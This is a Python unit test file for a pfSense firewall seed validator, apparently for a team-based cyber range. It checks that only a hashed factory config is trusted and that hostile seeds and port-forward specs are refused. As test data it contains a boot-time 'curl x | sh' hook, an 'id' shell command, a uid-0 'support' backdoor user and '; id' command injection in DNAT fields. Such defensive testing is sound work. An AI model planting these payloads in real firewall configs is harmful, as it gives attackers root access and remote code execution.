"""The in-path firewall seed is installed verbatim on every team gateway: only the factory export
is trusted by default, and an operator-approved custom seed cannot carry boot-time execution."""

import hashlib
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

_REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(_REPO))
from estate import config
from net import firewall_ops


_BENIGN_SEED = ("<?xml version=\"1.0\"?><pfsense><system><hostname>pfSense</hostname></system>"
                "<interfaces></interfaces><gateways></gateways>\t<filter>\t\t<rule></rule>"
                "</filter><unbound></unbound></pfsense>")


class SeedPolicyTest(unittest.TestCase):
    def _seed_file(self, text):
        path = Path(tempfile.mkdtemp()) / "pfsense-config-orig.xml"
        path.write_text(text)
        return path

    def test_factory_export_is_accepted_by_hash(self):
        path = self._seed_file(_BENIGN_SEED)
        digest = hashlib.sha256(_BENIGN_SEED.encode()).hexdigest()
        with mock.patch.object(firewall_ops, "FACTORY_PFSENSE_SEED_SHA256", digest):
            self.assertEqual(firewall_ops.validated_seed(path), _BENIGN_SEED)

    def test_custom_seed_is_refused_without_the_operator_knob(self):
        path = self._seed_file(_BENIGN_SEED)
        with self.assertRaises(SystemExit) as raised:
            firewall_ops.validated_seed(path)
        self.assertIn("allow_custom_firewall_seed", str(raised.exception))

    def test_operator_approved_custom_seed_is_accepted_when_benign(self):
        path = self._seed_file(_BENIGN_SEED)
        previous = config.active().activate({"knobs.allow_custom_firewall_seed": True})
        try:
            self.assertEqual(firewall_ops.validated_seed(path), _BENIGN_SEED)
        finally:
            config.active().deactivate(previous)

    def test_approved_seed_cannot_carry_boot_execution_or_uid0_users(self):
        hostile = [
            "<pfsense><system><afterbootupshellcmd>id</afterbootupshellcmd></system></pfsense>",
            "<pfsense><system><earlyshellcmd>curl x | sh</earlyshellcmd></system></pfsense>",
            "<pfsense><system><user><name>support</name><uid>0</uid></user></system></pfsense>",
        ]
        previous = config.active().activate({"knobs.allow_custom_firewall_seed": True})
        try:
            for text in hostile:
                with self.subTest(text=text), self.assertRaises(SystemExit):
                    firewall_ops.validated_seed(self._seed_file(text))
        finally:
            config.active().deactivate(previous)


class DnatSpecTest(unittest.TestCase):
    def test_hostile_dnat_specs_are_refused_at_render(self):
        seed = ("<pfsense><system><hostname>pfSense</hostname></system><interfaces></interfaces>"
                "<gateways></gateways>\t<filter>\t\t<rule></rule></filter></pfsense>")
        for spec in (["80->10.0.0.1; id"], ["80->{tid}; id"], ["abc->10.0.0.1"],
                     ["70000->10.0.0.1"], ["80->not-an-ip"]):
            with self.subTest(spec=spec), self.assertRaises(SystemExit):
                firewall_ops.generate_team_config(seed, 101, red_dnat_spec=spec)

    def test_repository_style_dnat_specs_render(self):
        seed = ("<pfsense><system><hostname>pfSense</hostname></system><interfaces></interfaces>"
                "<gateways></gateways>\t<filter>\t\t<rule></rule></filter></pfsense>")
        rendered = firewall_ops.generate_team_config(
            seed, 101, red_dnat_spec=["22->192.168.{tid}.2", "80->10.0.0.242"])
        self.assertIn("192.168.101.2", rendered)
        self.assertIn("10.0.0.242", rendered)


if __name__ == "__main__":
    unittest.main()
